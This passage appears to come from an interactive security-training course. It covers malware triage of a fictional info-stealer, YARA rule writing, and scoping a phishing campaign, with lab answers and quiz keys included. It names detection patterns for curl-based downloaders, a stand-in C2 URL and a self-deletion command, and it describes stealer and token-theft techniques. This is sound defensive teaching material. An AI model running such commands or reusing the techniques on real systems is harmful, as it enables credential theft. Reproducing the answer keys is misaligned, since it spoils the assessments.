<tr><td>Startup folder: <code>%APPDATA%\\Microsoft\\Windows\\Start Menu\\Programs\\Startup</code></td><td>T1547.001</td></tr>
<tr><td>Scheduled tasks</td><td>T1053.005 Scheduled Task</td></tr>
<tr><td>New or modified services</td><td>T1543.003 Windows Service</td></tr>
<tr><td>WMI event subscriptions</td><td>T1546.003</td></tr>
</table>

<h4>Info-stealers</h4>
<p>Commodity <strong>info-stealers</strong> are sold or rented as a service. They grab saved browser passwords and cookies (T1555.003 Credentials from Web Browsers, T1539 Steal Web Session Cookie), autofill data, crypto wallets, chat app tokens and system details, zip them, and upload them to the C2 in one burst (T1041 Exfiltration Over C2 Channel). Many delete themselves afterwards. Stolen cookies let a buyer reuse a live session without the password or MFA, and stolen corporate logins are resold to ransomware crews. When a stealer runs on a Kestrel laptop, assume every credential and session saved in that browser is compromised, including personal and third-party sites, not only the AD account.</p>

<h4>A 45-minute triage workflow</h4>
<p>Put the pieces in order and a Tier 1 analyst can triage most commodity malware in under an hour:</p>
<ol>
<li><strong>Identify (5 minutes).</strong> Hash the file, search the hash in threat intelligence, and check the real file type with <code>file</code> or Detect It Easy. A hit on a known family saves time, but keep going: you still need what it did on <em>your</em> host.</li>
<li><strong>Static look (15 minutes).</strong> PEStudio for sections, entropy and flagged imports; unpack if it is UPX; FLOSS for strings; capa for a capability list. Write down every candidate IOC and every capability with the evidence that supports it.</li>
<li><strong>Dynamic look (15 minutes).</strong> Run it in the sandbox (or read the automated report). Confirm or reject each static guess: did it really contact the domain, write the Run key, read the browser files?</li>
<li><strong>Host check (5 minutes).</strong> Compare the sandbox behavior with the EDR timeline from the real victim. Sandboxes use their own user names and paths, so translate <code>C:\\Users\\admin</code> to the victim's profile, and look for the same mutex, file names and Run value on the real host.</li>
<li><strong>Write it up (5 minutes).</strong> Verdict, family behavior, capabilities, IOCs, ATT&amp;CK techniques, what the victim must treat as compromised, and a detection (a YARA rule for the file, plus a SIEM search for the behavior).</li>
</ol>
<p>The write-up is what other people act on. The help desk needs to know which passwords to reset; the network team needs the domains and IPs to block; the detection engineer needs the YARA rule and the behaviors; the SOC manager needs one sentence on impact. Lead with the verdict and the impact, then the evidence. Separate what you <em>observed</em> (in the sandbox or on the host) from what you <em>infer</em> from static analysis, because a capability in the code is not proof that it ran on the victim.</p>
<p>Two habits separate good triage from guesswork. First, every claim gets a piece of evidence: "steals browser passwords" is backed by the <code>Login Data</code> path, the SQL query string, the CryptUnprotectData import, and the sandbox file reads. Second, every IOC gets a context: a domain is far more useful in a blocklist when the ticket says it is the exfiltration endpoint, first seen today, and contacted by one host.</p>

<h4>YARA</h4>
<p><strong>YARA</strong> describes a family of files by the strings and byte patterns they contain, plus a condition. The same rule runs on a single file, a folder of samples, memory, or inside EDR and email gateways that support it.</p>
<pre class="data">import "pe"

rule Kestrel_LNK_Curl_Downloader
{
    meta:
        author      = "Kestrel SOC"
        description = "Shortcut that runs cmd.exe and curl to fetch an EXE"
        date        = "2027-02-17"
    strings:
        $lnk  = { 4C 00 00 00 01 14 02 00 }
        $cmd  = "cmd.exe" ascii wide nocase
        $curl = "curl -s -o" ascii wide nocase
        $dom  = "cargo-docs.test" ascii wide nocase
        $re   = /dl\\.[a-z0-9-]{3,30}\\.test\\/[a-z]{2,8}\\.exe/ ascii wide
    condition:
        $lnk at 0 and filesize &lt; 10KB and $cmd and ($curl or $dom or $re)
}</pre>
<ul>
<li><strong>meta:</strong> descriptive key-value pairs. They do not affect matching.</li>
<li><strong>strings:</strong> each starts with <code>$</code>. Three kinds: <strong>text</strong> in quotes, <strong>hex</strong> in braces, and <strong>regular expressions</strong> between slashes.</li>
<li><strong>Text modifiers:</strong> <code>nocase</code> (ignore case), <code>ascii</code> (one byte per character, the default), <code>wide</code> (UTF-16LE: each character followed by a zero byte), <code>fullword</code> (must not be part of a longer word). <code>wide</code> alone stops matching ASCII, so write <code>ascii wide</code> to match both. Shortcut strings like the ones above are stored wide.</li>
<li><strong>Hex strings:</strong> <code>??</code> is a wildcard byte, <code>[2-4]</code> a jump of two to four bytes, <code>( 6A 40 | 68 00 30 )</code> alternatives. <code>{ 4C 00 00 00 01 14 02 00 }</code> is the start of every LNK header.</li>
<li><strong>condition:</strong> a Boolean expression. <code>$a</code> (found), <code>#a &gt; 3</code> (found more than three times), <code>$a at 0</code> (at offset 0), <code>$a in (0..1024)</code>, <code>any of them</code>, <code>all of them</code>, <code>2 of ($s*)</code>, <code>filesize &lt; 2MB</code>, <code>uint16(0) == 0x5A4D</code> (the file starts with MZ; integers are read little-endian).</li>
<li><strong>Modules:</strong> <code>import "pe"</code> enables PE-aware conditions such as <code>pe.imports("crypt32.dll", "CryptUnprotectData")</code> or <code>pe.number_of_sections == 3</code>.</li>
</ul>
<p>Run it with <code>yara -s rule.yar sample.ex_</code> (<code>-s</code> prints the matching strings) or <code>yara -r rule.yar C:\\samples\\</code> to recurse a folder.</p>
<p>Good rules are specific and tested. Prefer strings unique to the family (a mutex, a C2 path, an odd SQL query, a PDB path) over strings every program has (<code>kernel32.dll</code>, <code>http://</code>). Combine several weaker strings with <code>2 of</code> instead of trusting one. Anchor on file type and size so the rule stays fast and does not hit documents about the malware. Then test against the samples you have <em>and</em> a folder of clean software before deploying, and remember that a rule written against a packed file only finds that packed file.</p>
<div class="callout"><strong>Exam tip:</strong> Static analysis examines the file without running it (hashes, strings, imports, sections, PE headers). Dynamic analysis runs it and observes behavior (processes, network, files, registry). High entropy plus few imports means packed. In YARA, <code>wide</code> means UTF-16LE, and the condition section decides the match.</div>
` },
      lab: {
        title: 'Triage InvoiceViewer.exe',
        intro: `<p>Wednesday 2027-02-17. On Tuesday afternoon EDR flagged <code>InvoiceViewer.exe</code> on KST-LT-0226 (nsanders, Engineering) a minute after she opened Shipping_Docs.lnk from the A3 ISO. The host was isolated and the sample collected to <code>~/case-0217</code> on KST-SANDBOX-01, next to the automated sandbox report. Work the static triage yourself in the shell: hashes, file type, packer, unpacking, sections and imports, strings and capabilities. Then turn the sandbox report into a timeline, and finish in the Kestrel YARA Lab by testing the night shift's draft rule against six samples and three benign Kestrel files. Paths in the sandbox report use its own test user, <code>admin</code>.</p>`,
        tools: [
          { id: 'terminal', scenario: 'w06-malware', label: 'Open a shell on KST-SANDBOX-01' },
          { id: 'yara', scenario: 'w06-samples', label: 'Open Kestrel YARA Lab' },
          { id: 'decoder', scenario: 'w06-obfuscated', label: 'Open CyberChef' }
        ],
        steps: [
          { text: 'Hash the sample with md5sum, sha1sum and sha256sum before anything else, then run file and diec. Record the type, compiler and packer (task 1).', min: 5 },
          { text: 'Run pecheck on the packed sample. Unpack it with upx -d -o ~/work/InvoiceViewer_unpacked.ex_ (the evidence folder is read-only), hash the result (task 2) and run pecheck again. Write down three signs of packing you can now prove.', min: 8 },
          { text: 'Group the unpacked imports by capability (credential theft, persistence, networking, anti-analysis, file operations), then run capa on the unpacked file and compare (task 3).', min: 6 },
          { text: 'Run strings and then floss on the unpacked file. Which strings does plain strings miss, and why? Decode the Base64 string with base64 -d or CyberChef (tasks 4 and 5).', min: 8 },
          { text: 'Read sandbox-report.txt with grep and less. Build a timeline (execution, copy, persistence, credential access, exfiltration, self-deletion) and map each step to an ATT&CK technique (tasks 6 to 8).', min: 10 },
          { text: 'Open the YARA Lab. Predict which test files the night shift rule matches, run it, and name the part of the condition that failed for each miss (task 9). Fix $mtx and run it again (task 10), then write a second rule that catches the packed form without hitting B1 to B3.', min: 13 }
        ],
        tasks: [
          { q: 'Which packer was used on InvoiceViewer.exe?', accept: ['UPX', 'upx 4.02', 'upx4.02', 'upx 4.0.2'], hint: 'file and diec both say it; the section names agree.', explain: 'UPX. Three signs agree: the section names UPX0 and UPX1, UPX0 with a large virtual size and zero raw size, and UPX1 with entropy 7.93. The packed import list is tiny and dominated by LoadLibraryA and GetProcAddress (UPX keeps one import from each DLL). upx -d restores the original.' },
          { q: 'What is the SHA-256 of the unpacked file?', accept: ['85c3b55d398804a70217d44a3088d3b90ffb769235518fbe1a86a0ac4a7fdb1a'], hint: 'upx -d -o ~/work/InvoiceViewer_unpacked.ex_ InvoiceViewer.ex_, then sha256sum on the output.', explain: '85c3b55d398804a70217d44a3088d3b90ffb769235518fbe1a86a0ac4a7fdb1a. Record both hashes in the case: EDR and threat intelligence may know the sample by either one, and the unpacked hash is the one that stays stable when the attacker repacks the same build.' },
          { q: 'Which imported function does the stealer use to decrypt data protected by Windows DPAPI, such as the browser\'s master key?', accept: ['CryptUnprotectData'], hint: 'pecheck on the unpacked file, CRYPT32.dll.', explain: 'CryptUnprotectData decrypts DPAPI-protected data for the current user. Chromium browsers protect the key in "Local State" (the encrypted_key value under os_crypt) this way, and the BCrypt functions then decrypt the saved passwords with that key. The imports, the strings and capa\'s "decrypt data using DPAPI" all point to browser credential theft (T1555.003).' },
          { q: 'Decode the Base64 string that FLOSS finds. What is the C2 domain?', accept: ['telemetry-sync.test', 'telemetry-sync[.]test'], hint: 'floss ~/work/InvoiceViewer_unpacked.ex_ | grep aHR0 | base64 -d', explain: 'aHR0cHM6Ly90ZWxlbWV0cnktc3luYy50ZXN0L2dhdGUucGhw decodes to https://telemetry-sync.test/gate.php, which matches the POST in the sandbox network section.' },
          { q: 'What mutex does the stealer create?', accept: ['GCx-7731-mtx', 'gcx-7731-mtx'], hint: 'FLOSS UTF-16LE strings, or the MUTEXES section of the report. Notice that strings alone does not find it.', explain: 'GCx-7731-mtx stops a second copy from running. It is stored as UTF-16LE, which is why plain strings (ASCII only) misses it and FLOSS finds it. Because the name is fixed, it is a good host IOC and a good YARA string, as long as you match it as wide.' },
          { q: 'What is the name of the Run key value the stealer writes for persistence?', accept: ['SyncHelper'], hint: 'grep -A1 REGISTRY sandbox-report.txt', explain: 'HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\SyncHelper points to the copy in AppData, so it starts at every logon of that user: T1547.001 Boot or Logon Autostart Execution: Registry Run Keys / Startup Folder.' },
          { q: 'What file name does the stealer copy itself to?', accept: ['syncsvc.exe', 'syncsvc'], hint: 'PROCESS TREE and FILES sections.', explain: 'It copies itself to %APPDATA%\\Microsoft\\SyncHelper\\syncsvc.exe (same SHA-256), runs the copy, and deletes the original from Temp with cmd.exe /c timeout /t 3 & del (T1070.004). Searching for the original name alone would miss it on other hosts.' },
          { q: 'Which IP address received the stolen data?', accept: ['203.0.113.45', '203.0.113[.]45'], hint: 'grep POST sandbox-report.txt', explain: 'The POST to telemetry-sync.test/gate.php went to 203.0.113.45:443 with 32,190 bytes sent, about the size of the gc_7731.zip archive (T1041 Exfiltration Over C2 Channel). Block the domain and IP at the proxy and firewall, and search proxy and DNS logs for both.' },
          { q: 'YARA Lab: how many of the six test files (F1 to F6) does the night shift\'s draft rule match?', accept: ['2', 'two'], hint: 'Run the rule as given. For each miss, check the condition parts in order: MZ, size under 600 KB, ($c2 or $mtx), and 2 of the three path and SQL strings.', explain: 'F2 and F5 match. F1 is packed, so none of the strings exist in readable form. F3 is a PDF, so uint16(0) == 0x5A4D fails. F4 is 702 KB, over the size limit. F6 has the mutex only in ASCII, but $mtx is wide only, and it has no $c2, so ($c2 or $mtx) fails.' },
          { q: 'YARA Lab: change $mtx to match both encodings (ascii wide) and run the rule again. How many of all nine files match now?', accept: ['3', 'three'], hint: 'Only the modifier on $mtx changes. Check that B1 to B3 still do not match.', explain: 'F2, F5 and F6 match. F6 now satisfies ($c2 or $mtx) through the ASCII mutex, and it already had Login Data and FROM logins. F4 still fails on size and F1 on packing, and none of the benign files match. Next fixes: raise or drop the size limit, and add a second rule for the packed form (UPX section names plus the MZ check).' }
        ]
      },
      check: { questions: [
        { q: 'A PE file has three sections named UPX0, UPX1 and .rsrc, imports only six functions, and one section has entropy of 7.9. What is the MOST likely explanation?', options: ['The file is a .NET assembly', 'The file is packed', 'The file is digitally signed', 'The file is a DLL'], answer: 1, explain: 'Packer section names, a near-8 entropy section and a tiny import table are the classic signs of packing. UPX can be reversed with upx -d.' },
        { q: 'An analyst needs to know whether a suspicious file is already known to threat intelligence without exposing it. What should they do FIRST?', options: ['Upload the file to a public sandbox', 'Email it to the vendor', 'Search for the file\'s SHA-256 hash', 'Run it on a test laptop'], answer: 2, explain: 'A hash lookup reveals nothing about the file. Uploading makes the sample available to others, which can tip off the attacker and leak internal data inside the file.' },
        { q: 'Which import combination MOST strongly suggests process injection?', options: ['CreateFileW, ReadFile, WriteFile, CloseHandle', 'VirtualAllocEx, WriteProcessMemory, CreateRemoteThread', 'GetSystemTime, Sleep, GetTickCount, ExitProcess', 'RegOpenKeyExW, RegSetValueExW, RegCloseKey'], answer: 1, explain: 'Allocating memory in another process, writing to it and starting a thread there is the classic injection sequence.' },
        { q: 'FLOSS reports a domain name only under "stack strings", not in static strings. What does that tell the analyst?', options: ['The string was built at run time to hide it from simple string extraction', 'The domain is benign, because real malware always stores its C2 in static strings', 'The file is not packed, because FLOSS could emulate its code', 'The domain is stored in the resources section, not in the code'], answer: 0, explain: 'Stack strings are assembled character by character at run time. A string that only appears there was deliberately hidden from tools like strings, which is itself suspicious.' },
        { q: 'A YARA rule contains $m = "GlobalMtx01" wide. The sample stores the string only in ASCII. Will $m match?', options: ['Yes, because YARA searches both ASCII and UTF-16LE forms by default', 'Yes, because wide also implies nocase and ascii for text strings', 'No, because wide alone matches only UTF-16LE; ascii wide is needed for both', 'No, because YARA cannot match mutex names, only file content'], answer: 2, explain: 'Adding wide removes the default ascii matching. To match both encodings, write ascii wide.' },
        { q: 'Which YARA condition requires the file to begin with the MZ header?', options: ['uint16(0) == 0x5A4D', 'uint16(0) == 0x4D5A', '$mz at 1', 'filesize == 0x4D5A'], answer: 0, explain: 'uint16 reads two bytes little-endian. The bytes 4D 5A ("MZ") read as the integer 0x5A4D.' },
        { q: 'A sandbox run of a suspicious file shows no network traffic, no file changes and no child processes after 60 seconds. Static analysis shows long Sleep calls and strings such as vmtoolsd.exe and VBoxService.exe. What is the BEST conclusion?', options: ['The file is benign, because a full 60-second sandbox run showed no network, file or process activity', 'It is probably evading the sandbox; rerun longer or interactively and rely on static findings', 'The sandbox is broken, because every sample produces some file activity', 'The file only targets Linux, so the Windows sandbox could not run it'], answer: 1, explain: 'Long sleeps and checks for virtualization processes are common sandbox evasion. A quiet run is not a clean verdict.' },
        { q: 'A sandbox report shows HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\Updater set to a file in AppData. Which ATT&CK technique applies?', options: ['T1053.005 Scheduled Task', 'T1543.003 Windows Service', 'T1546.003 Windows Management Instrumentation Event Subscription', 'T1547.001 Registry Run Keys / Startup Folder'], answer: 3, explain: 'A Run key value that launches a program at logon is T1547.001.' },
        { q: 'An info-stealer ran for two minutes on a user\'s laptop before EDR isolated it. Which response step is MOST important beyond reimaging the laptop?', options: ['Treat every password and session saved in that browser as compromised: reset and revoke them all', 'Reset only the user\'s Active Directory password, since that is the corporate account the attacker wants', 'Block the user\'s email address at the gateway so the stealer cannot send mail', 'Wait for the antivirus vendor to name the family before taking any action'], answer: 0, explain: 'Stealers take saved passwords and cookies for every site in the browser. Stolen session cookies can bypass MFA, so sessions must be revoked as well as passwords reset, across all affected services.' },
        { q: 'Which statement BEST describes the difference between static and dynamic analysis?', options: ['Static analysis relies on YARA rules and signatures; dynamic analysis relies on file hashes and reputation', 'Static analysis is done on Linux; dynamic analysis is done on Windows', 'Dynamic analysis only works on packed files; static works on all others', 'Static examines the file without running it; dynamic runs it in a controlled place and watches'], answer: 3, explain: 'Static: hashes, strings, imports, headers, sections. Dynamic: process, file, registry and network behavior while the sample runs.' }
      ] },
      submit: {
        prompt: 'Write the malware triage summary for the case on KST-LT-0226 (nsanders). Cover: what the file is (type, packer, family behavior), its capabilities with the evidence for each, a timeline of what it did when run, the host and network IOCs (defanged), the ATT&CK techniques, and what Kestrel must now treat as compromised for nsanders and why. End with two improvements to the night shift YARA rule and the reason for each.',
        minWords: 250,
        rubric: ['Identifies the file as a UPX-packed info-stealer with supporting evidence', 'Timeline covers copy, persistence, credential access, exfiltration and self-deletion', 'IOCs are complete and defanged (domain, IP, hashes, mutex, file path, Run value)', 'Explains that browser-saved credentials and sessions are compromised, not only the AD password', 'Gives two concrete YARA improvements tied to the test results']
      }
    },
    {
      n: 4,
      title: 'Scenario "Invoice overdue"',
      summary: 'Scope a credential-phishing campaign across 40 users and write the containment plan.',
      learn: { html: `
<p>One reported email is rarely one email. When a user reports a phish, the real questions are: who else got it, who clicked, who typed their password, which accounts the attacker is now using, and what the attacker did with them. Today you answer those from three log sources and turn the answer into a containment plan.</p>

<h4>The campaign funnel</h4>
<p>Think of a phishing campaign as a funnel. Each stage needs a different log source and a different response:</p>
<table>
<tr><th>Stage</th><th>Question</th><th>Evidence</th><th>Response for users at this stage</th></tr>
<tr><td>Targeted</td><td>Who was sent the message?</td><td>Mail trace (all statuses)</td><td>Nothing beyond blocking, if it never arrived.</td></tr>
<tr><td>Delivered</td><td>Whose mailbox holds it now?</td><td>Mail trace status Delivered</td><td>Purge the message; tell them it was removed.</td></tr>
<tr><td>Clicked</td><td>Who opened the link?</td><td>Proxy or DNS logs, gateway click logs</td><td>Check the endpoint for downloads; awareness follow-up.</td></tr>
<tr><td>Submitted</td><td>Who typed credentials?</td><td>Proxy POST to the phishing host</td><td>Treat the password as known to the attacker: reset it.</td></tr>
<tr><td>Compromised</td><td>Which accounts did the attacker sign in to?</td><td>Identity provider sign-in logs</td><td>Full account compromise response.</td></tr>
<tr><td>Acted</td><td>What did the attacker do inside?</td><td>Mailbox and cloud audit logs</td><td>Undo each action; widen the scope if they moved on.</td></tr>
</table>
<p>Your scope statement is the count and the list of accounts at each stage. "We think a few people clicked" is not a scope.</p>

<h4>Finding every copy in the mail trace</h4>
<p>The mail trace (message trace) is the gateway's or Exchange's record of each message: time, envelope sender, header From, recipient, subject, status, sending IP, Message-ID and size. Start from the reported message and pivot on every attribute an attacker reuses:</p>
<ul>
<li><strong>Sender address and domain</strong> (header From and envelope). Attackers rotate these, so do not stop here.</li>
<li><strong>Sending IP</strong> from the first trustworthy Received hop.</li>
<li><strong>Subject</strong>, including small variations ("RE:", different invoice numbers). Search with wildcards.</li>
<li><strong>URL domain and attachment hash</strong>, which change less often than subjects.</li>
<li><strong>Message-ID pattern</strong>. Kits often generate IDs with a fixed prefix.</li>
<li><strong>Time window</strong>. A burst of similar messages in a few minutes is a campaign.</li>
</ul>
<p>Count distinct recipients, not rows: one recipient can get two copies. Then split by status. Delivered messages are still in mailboxes; Quarantined and Rejected ones never reached the user (unless someone releases them from quarantine, so check release logs too).</p>
<pre class="data">index=email sourcetype=kestrel:mailtrace subject="Invoice overdue*"
| stats dc(recipient) AS recipients count AS messages BY status sender_ip</pre>
<p>In a Microsoft 365 tenant with Defender, the same question in KQL advanced hunting:</p>
<pre class="data">EmailEvents
| where Timestamp &gt; ago(2d)
| where SenderFromDomain == "brightline-steel.example" or Subject startswith "Invoice overdue"
| summarize Recipients = dcount(RecipientEmailAddress) by DeliveryAction, DeliveryLocation, SenderIPv4</pre>
<p><code>EmailUrlInfo</code> holds the URLs extracted from each message (join on <code>NetworkMessageId</code>), and <code>UrlClickEvents</code> holds clicks on links that the Safe Links feature protects, with an <code>ActionType</code> such as ClickAllowed or ClickBlocked and the user's <code>AccountUpn</code>.</p>

<h4>Who clicked, who submitted</h4>
<p>Web proxy logs show each user's requests to the phishing host. A <strong>GET</strong> to the lure URL means the user clicked and the page loaded. A <strong>POST</strong> to the login path means the user submitted the form: credentials were sent. Look at the bytes sent too: a credential POST is small (a few hundred bytes to a few KB); a page load sends little and receives a lot.</p>
<pre class="data">index=proxy sourcetype=kestrel:proxy url="*brightline-invoices.test*"
| stats dc(user) AS users values(user) AS who earliest(_time) AS first BY method action</pre>
<p>Watch for traps when you count:</p>
<ul>
<li>The same user clicking twice is one clicker. Use distinct counts.</li>
<li>A user visiting the <em>real</em> supplier site is not a clicker. Compare the domain character by character.</li>
<li>A request blocked by the proxy still shows intent to click, but nothing loaded. Record it separately.</li>
<li>Clicks from phones or home networks do not reach the corporate proxy. If the email gateway rewrites links, its click log covers them; otherwise the sign-in logs are your safety net.</li>
<li>Requests from the email gateway's own link scanner can look like clicks in some logs. They come from the gateway's IP and happen seconds after delivery.</li>
</ul>

<h4>Who got compromised</h4>
<p>The identity provider's sign-in logs show what the attacker did with the credentials. For an adversary-in-the-middle (AiTM) kit, the pattern is distinctive:</p>
<ol>
<li>Seconds after the user's POST, a sign-in for that user appears from the <strong>kit's IP</strong>, not the user's. The kit relayed the password and the user approved MFA through it, so the log shows MFA completed.</li>
<li>Minutes to hours later, more sign-ins from that IP, often to Exchange Online, with the authentication detail <strong>"MFA requirement satisfied by claim in the token."</strong> That is the stolen session token being replayed: no password and no new MFA prompt.</li>
<li>The device is unmanaged and non-compliant, the user agent differs from the company standard, and the location is unusual.</li>
</ol>
<p>Read the result code for each attempt from the attacker's IP. In Entra ID sign-in logs, <code>0</code> is success, <code>50126</code> is an invalid user name or password (the user may have typed the wrong password into the phish), and <code>53003</code> means Conditional Access blocked the sign-in. A success is a compromised account. A 53003 means a policy stopped the attacker, but the attacker still knows a working password, so that account still needs a reset.</p>
<pre class="data">SigninLogs
| where TimeGenerated &gt; ago(1d)
| where IPAddress == "192.0.2.199"
| summarize Attempts = count(), Results = make_set(ResultType), Apps = make_set(AppDisplayName) by UserPrincipalName</pre>
<p>Then pivot outward: search the whole tenant for any sign-in from the attacker's IP (users who were phished from a personal device will not appear in the proxy logs) and for the same unusual user agent from other IPs.</p>

<h4>Joining the sources into one funnel</h4>
<p>Each log uses a different user identifier: the proxy logs the short account name (<code>mreyes</code>), the sign-in log the user principal name (<code>mreyes@kestrelmfg.example</code>), and the mail trace the email address. Normalize them to one key before you combine them. Splunk has a <code>join</code> command, but experienced analysts usually avoid it (it is slow and silently truncates large subsearches) and instead search both sources at once and let <code>stats</code> group them by the shared key. Once you have found the attacker's IP, put it in place of <code>ATTACKER_IP</code> and this search runs in Kestrel Search, lining up each submission with the attacker's first sign-in for the same user:</p>
<pre class="data">(index=proxy sourcetype=kestrel:proxy method=POST url="*brightline-invoices.test/common/login*")
  OR (index=cloud sourcetype=azure:aad:signin ip_address="ATTACKER_IP")
| eval upn=lower(coalesce(user_principal_name, user."@kestrelmfg.example"))
| eval submitted=if(sourcetype="kestrel:proxy", _time, null()),
       attacker=if(sourcetype="azure:aad:signin", _time, null())
| stats min(submitted) AS submitted min(attacker) AS attacker_first values(result_type) AS results BY upn
| eval gap_sec=attacker_first-submitted
| table upn submitted attacker_first gap_sec results</pre>
<p>A gap of a few seconds between the POST and the attacker's first sign-in is the fingerprint of an AiTM kit relaying the session live. A gap of hours or days suggests the credentials were harvested and used later, or sold. The same logic works in any tool, from KQL to a spreadsheet: normalize the key, then group.</p>
<p>Build the final funnel as one table with one row per user who reached at least the click stage, and columns for each stage with a time or a blank. That table drives the containment plan directly: every row with a submission time gets a password reset, every row with a successful attacker sign-in gets the full compromised-account response, and the counts at the top become the executive summary.</p>

<h4>Mistakes that make a scope wrong</h4>
<ul>
<li><strong>Stopping at the first pivot.</strong> Searching only the reported sender misses the second wave from a new address. Search by infrastructure too.</li>
<li><strong>Counting rows instead of people.</strong> Two clicks from one user is one clicker; one message to a distribution list may be dozens of recipients.</li>
<li><strong>Trusting the time zone.</strong> Mail trace, proxy and sign-in exports may use different zones. Convert everything to UTC before you build the timeline.</li>
<li><strong>Treating "blocked" as "safe".</strong> A Conditional Access block or a failed password still means the attacker has, or nearly has, a working credential.</li>
<li><strong>Forgetting devices outside the proxy.</strong> Users who opened the email on a phone leave no proxy record. The sign-in log, searched by the attacker's IP, catches them.</li>
<li><strong>Closing at containment.</strong> The scope is not final until you have checked what the attacker did with each compromised account.</li>
</ul>

<h4>What attackers do next</h4>
<p>Credential-phishing campaigns against finance and purchasing staff usually aim at business email compromise. In the mailbox and cloud audit logs (the Microsoft 365 Unified Audit Log), look for:</p>
<table>
<tr><th>Action</th><th>Audit evidence</th><th>ATT&amp;CK</th></tr>
<tr><td>Inbox rule that hides replies, often moving mail with "invoice", "payment" or "wire" to RSS Feeds, Archive or Deleted Items and marking it read</td><td>New-InboxRule, Set-InboxRule from the attacker IP</td><td>T1564.008 Hide Artifacts: Email Hiding Rules</td></tr>
<tr><td>Forwarding mail outside the company</td><td>Set-Mailbox with ForwardingSmtpAddress, or a rule that forwards</td><td>T1114.003 Email Collection: Email Forwarding Rule</td></tr>
<tr><td>Registering the attacker's own MFA method or device</td><td>Security info registration events in the Entra audit log</td><td>T1098.005 Account Manipulation: Device Registration</td></tr>
<tr><td>Reading mail and searching for invoices</td><td>MailItemsAccessed, search activity</td><td>T1114.002 Email Collection: Remote Email Collection</td></tr>
<tr><td>Sending new phishing from the trusted mailbox</td><td>Send events, mail trace from the user to many recipients</td><td>T1534 Internal Spearphishing</td></tr>
<tr><td>Granting consent to an app for long-term access</td><td>Consent to application events</td><td>T1528 Steal Application Access Token</td></tr>
</table>
<p>A hidden rule in an accounts payable mailbox is a five-alarm finding: it means the attacker plans to answer supplier and payment emails while the real user never sees the replies.</p>

<h4>Containment: what, for whom, in which order</h4>
<p>Containment is done per funnel stage. The goal is to stop the attacker's access first, then remove the lure, then clean up and harden.</p>
<ol>
<li><strong>Block the infrastructure.</strong> Phishing domain and every redirect hop at the proxy and DNS; sender domain and sending IPs at the gateway (and in the Microsoft 365 Tenant Allow/Block List if used); the attacker's sign-in IP in a Conditional Access named location set to block. Blocks are fast and reversible, so do them as soon as the indicators are confirmed.</li>
<li><strong>Compromised accounts (successful attacker sign-in):</strong> block sign-in or disable the account, <strong>revoke all sessions and refresh tokens</strong> (Entra ID "Revoke sessions", or <code>Revoke-MgUserSignInSession</code> in Microsoft Graph PowerShell), reset the password, remove any MFA method or device the attacker registered, delete malicious inbox rules and forwarding, review app consents, and check Sent Items for internal phishing. Then re-enable the account and have the user re-register MFA. Escalate: confirmed account compromise is P2 at minimum, P1 if the account is privileged.</li>
<li><strong>Submitted but not compromised:</strong> reset the password and revoke sessions as a precaution. The attacker holds a valid password even if a policy or a typo stopped them this time.</li>
<li><strong>Clicked only:</strong> no reset needed if the logs show no POST, but check the endpoint for downloads and include them in follow-up awareness.</li>
<li><strong>Delivered:</strong> purge every copy. In Microsoft 365 you can soft- or hard-delete from Threat Explorer, or create a Purview compliance search for the message and run <code>New-ComplianceSearchAction -SearchName "Invoice overdue" -Purge -PurgeType SoftDelete</code>. Confirm with a second search that nothing is left.</li>
<li><strong>Hunt for what you missed:</strong> tenant-wide search for the attacker IP and user agent, new inbox rules in the last week, other domains on the same hosting IP, and the same lure with different senders.</li>
<li><strong>Communicate:</strong> tell the affected users what happened and what to do; warn Accounts Payable that any payment or bank change request from the compromised mailboxes in the last day must be verified by phone; notify the real supplier that its name is being impersonated.</li>
</ol>
<p>Order matters most in step 2. A password reset alone does <em>not</em> end a stolen session: an attacker holding a valid session cookie or refresh token keeps working until those are revoked or expire. If you reset the password but leave the attacker's MFA method in place, they can sign in again with the new password reset flow or MFA approval. And if you remove inbox rules before you revoke access, they can recreate them a minute later.</p>

<h4>Writing the phishing analysis report</h4>
<p>NIST SP 800-61 Rev. 3 frames incident response as part of the organization's wider cybersecurity risk management (aligned to the NIST CSF 2.0 functions), and stresses documenting incidents so lessons feed back into protection and detection. For a phishing campaign, a report that works for both leadership and engineers has this shape:</p>
<ol>
<li><strong>Executive summary:</strong> three or four sentences: what happened, how many users at each stage, current status, business risk.</li>
<li><strong>Timeline</strong> in UTC (with CST where people will read it): first delivery, first click, first submission, first attacker sign-in, report, each containment action.</li>
<li><strong>Scope:</strong> the funnel table with counts and account lists.</li>
<li><strong>Technical analysis:</strong> sender and authentication results, the lookalike domain, the kit behavior, the sign-in evidence, post-compromise actions.</li>
<li><strong>IOCs</strong>, defanged, with type and context.</li>
<li><strong>Actions taken and recommended</strong>, each with an owner.</li>
<li><strong>Detection and prevention improvements:</strong> rules (YARA, SIEM searches), policy changes (phishing-resistant MFA for finance, DMARC for lookalike monitoring, Conditional Access requiring compliant devices), and awareness.</li>
</ol>
<div class="callout"><strong>Exam tip:</strong> For AiTM or token theft, the correct containment answer includes revoking sessions or tokens, not just resetting the password. For OAuth consent phishing, it includes revoking the app's consent. For a user who submitted credentials but shows no successful attacker sign-in, the password still gets reset.</div>
` },
      lab: {
        title: 'Scope, contain and document the "Invoice overdue" campaign',
        intro: `<p>Thursday 2027-02-18, 16:45 UTC (10:45 CST). At 15:40 UTC Maria Reyes (mreyes) reported an email titled "Invoice overdue: INV-20417 final notice" from Brightline Steel, one of Kestrel's steel suppliers, saying the sign-in page "looked strange after I logged in." Kestrel's real supplier domain is <code>brightlinesteel.example</code> (registered 2011). The SOC added a proxy block for the phishing host at 16:40 UTC, and case #14 is now yours. The logs below run up to the moment you pick up the case. All times are UTC.</p>
<p>Work it the way a Tier 1 analyst would on the day. <strong>Scope</strong> the campaign in Kestrel Search: the button below loads the day's mail trace, proxy log and Entra ID sign-in log with the time range set to 18 February. Compare the campaign copy with the real supplier's mail in the Header Analyzer. <strong>Contain</strong> the accounts in Kestrel Identity Admin, where the attacker is still replaying stolen tokens. <strong>Document</strong> everything in case #14 in the Kestrel Case Manager, which becomes the backbone of your phishing analysis report.</p>`,
        search: { datasets: ['w06-mail-trace-2027-02-18', 'w06-proxy-2027-02-18', 'w06-signins-2027-02-18'], query: 'index=email sourcetype=kestrel:mailtrace subject="Invoice overdue*" | stats dc(recipient) AS recipients count AS messages BY status sender_ip', earliest: '02/18/2027:00:00:00', latest: '02/19/2027:00:00:00' },
        tools: [
          { id: 'mailhdr', scenario: 'w06-invoice-overdue', label: 'Open Kestrel Header Analyzer (campaign copies)' },
